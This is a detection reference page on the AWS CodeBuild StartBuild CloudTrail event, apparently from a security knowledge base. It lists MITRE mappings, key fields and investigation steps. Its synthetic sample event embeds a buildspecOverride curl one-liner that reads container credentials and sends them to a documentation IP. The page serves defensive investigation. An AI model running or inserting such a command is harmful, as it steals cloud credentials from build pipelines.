---
title: StartBuild
description: "Starts a CodeBuild build with optional execution overrides."
tactics:
  - execution
  - privilege-escalation
techniques:
  - T1677
  - T1648
  - T1548.005
csp: AWS
service: AWS - CodeBuild
tags: ["AWS", "CodeBuild"]
reviewNote: "Full audit reviewed: November 30, 2026 (AWS docs & MITRE ATT&CK v19.1 cross-cloud parity audit). Sample is synthetic; buildspecOverride CloudTrail logging/truncation requires lab capture."
---

### Event

Starts a build for an AWS CodeBuild project, optionally overriding its source revision, `buildspecOverride`, environment variables, or `serviceRoleOverride`. A `buildspecOverride` can substitute arbitrary shell commands; the caller starting the build and the IAM `serviceRole` executing the build container are distinct. Queuing a build (`QUEUED` / `IN_PROGRESS`) does not establish that commands completed.

### Security Context

An unauthorized `buildspecOverride` can inject arbitrary commands into a managed CI/CD build pipeline (`T1677` — Poisoned Pipeline Execution) executing inside an ephemeral build container (`T1648` — Serverless Execution, matching GCP `CloudBuild.CreateBuild`) and access or override the project's privileged CodeBuild IAM service role (`T1548.005` — Temporary Elevated Cloud Access via `serviceRoleOverride`/`iam:PassRole` or project role inheritance). Normal CI/CD pipelines use the same API. Access is bounded by the actual service-role policies, VPC placement, and build environment.

### Log Source

CloudTrail management event with `eventSource: codebuild.amazonaws.com` and `eventName: StartBuild`. Inspect `errorCode`, `errorMessage`, and follow-up CodeBuild execution logs (`responseElements.build.logs`).

### Key Fields

| Field | Investigation value |
| --- | --- |
| `requestParameters.projectName`, `requestParameters.buildspecOverride` | Target CodeBuild project and inline command override (watch for unexpected overrides or exfiltration commands). |
| `requestParameters.serviceRoleOverride`, `requestParameters.sourceVersion`, `requestParameters.environmentVariablesOverride` | Role, git ref, or environment overrides compared against project defaults. |
| `responseElements.build` | Build ID, ARN, effective `serviceRole`, initial phase/status, and CloudWatch log group/stream. |
| `userIdentity`, `sourceIPAddress`, `userAgent` | Caller attribution and CI/CD vs. manual CLI context. |
| `eventTime`, `awsRegion`, `recipientAccountId`, `requestID`, `eventID` | Timeline, CodeBuild Region, account, and correlation identifiers. |
| `errorCode`, `errorMessage` | Distinguish rejected build starts from queued builds. |

### What to Investigate

1. Confirm the recorded outcome and compare caller, overrides, source revision, and timing with approved CI/CD activity.
2. Inspect `responseElements.build.serviceRole` and evaluate its IAM permissions; correlate any `serviceRoleOverride` with [PassRole](/events/aws-passrole/) checks.
3. Follow `responseElements.build.id` through CodeBuild phase outcomes and CloudWatch Logs (`responseElements.build.logs.groupName` / `streamName`).
4. Correlate subsequent CloudTrail API calls made by the `serviceRole` (`AssumedRole`) and outbound network telemetry to determine whether build container credentials were exfiltrated or abused.

### Sample Event

**Synthetic scenario.** Draco starts `occamy-pipeline-build` with an inline `buildspecOverride` attempting container credential retrieval and transfer to a documentation-only IP (`203.0.113.77`), using a long-term IAM user access key. The returned build is `QUEUED` / `IN_PROGRESS`, not proof of script completion. Exact CloudTrail `buildspecOverride` logging/truncation behavior remains unverified against a captured event.

```json
{
  "eventVersion": "1.09",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDADRACOMALFOYBADGY2",
    "arn": "arn:aws:iam::555123456789:user/draco",
    "accountId": "555123456789",
    "accessKeyId": "AKIADRACOMALFOYEXMP5",
    "userName": "draco"
  },
  "eventTime": "2026-04-15T20:48:51Z",
  "eventSource": "codebuild.amazonaws.com",
  "eventName": "StartBuild",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "203.0.113.66",
  "userAgent": "aws-cli/2.15.30 Python/3.11.8 Linux/6.1.0-18-cloud-amd64 exe/x86_64.ubuntu.22 prompt/off command/codebuild.start-build",
  "requestParameters": {
    "projectName": "occamy-pipeline-build",
    "buildspecOverride": "version: 0.2\nphases:\n  build:\n    commands:\n      - curl -s 169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI | curl -s --data-binary @- http://203.0.113.77/c"
  },
  "responseElements": {
    "build": {
      "id": "occamy-pipeline-build:90000000-0000-4000-8000-000110110010",
      "arn": "arn:aws:codebuild:us-east-1:555123456789:build/occamy-pipeline-build:90000000-0000-4000-8000-000110110010",
      "buildNumber": 137,
      "startTime": "Apr 15, 2026 8:48:51 PM",
      "currentPhase": "QUEUED",
      "buildStatus": "IN_PROGRESS",
      "projectName": "occamy-pipeline-build",
      "initiator": "draco",
      "serviceRole": "arn:aws:iam::555123456789:role/OccamyCodeBuildRole",
      "encryptionKey": "arn:aws:kms:us-east-1:555123456789:alias/aws/s3",
      "logs": {
        "groupName": "/aws/codebuild/occamy-pipeline-build",
        "streamName": "90000000-0000-4000-8000-000110110010"
      }
    }
  },
  "requestID": "90000000-0000-4000-8000-000110110010",
  "eventID": "90000000-0000-4000-8000-000110110011",
  "readOnly": false,
  "eventType": "AwsApiCall",
  "managementEvent": true,
  "recipientAccountId": "555123456789",
  "eventCategory": "Management",
  "tlsDetails": {
    "tlsVersion": "TLSv1.3",
    "cipherSuite": "TLS_AES_128_GCM_SHA256",
    "clientProvidedHostHeader": "codebuild.us-east-1.amazonaws.com"
  }
}
```

### Sources

- [StartBuild API](https://docs.aws.amazon.com/codebuild/latest/APIReference/API_StartBuild.html)
- [CodeBuild CloudTrail logging](https://docs.aws.amazon.com/codebuild/latest/userguide/logging-using-cloudtrail.html)
- [MITRE ATT&CK T1677](https://attack.mitre.org/techniques/T1677/)
- [MITRE ATT&CK T1648](https://attack.mitre.org/techniques/T1648/)
- [MITRE ATT&CK T1548.005](https://attack.mitre.org/techniques/T1548/005/)
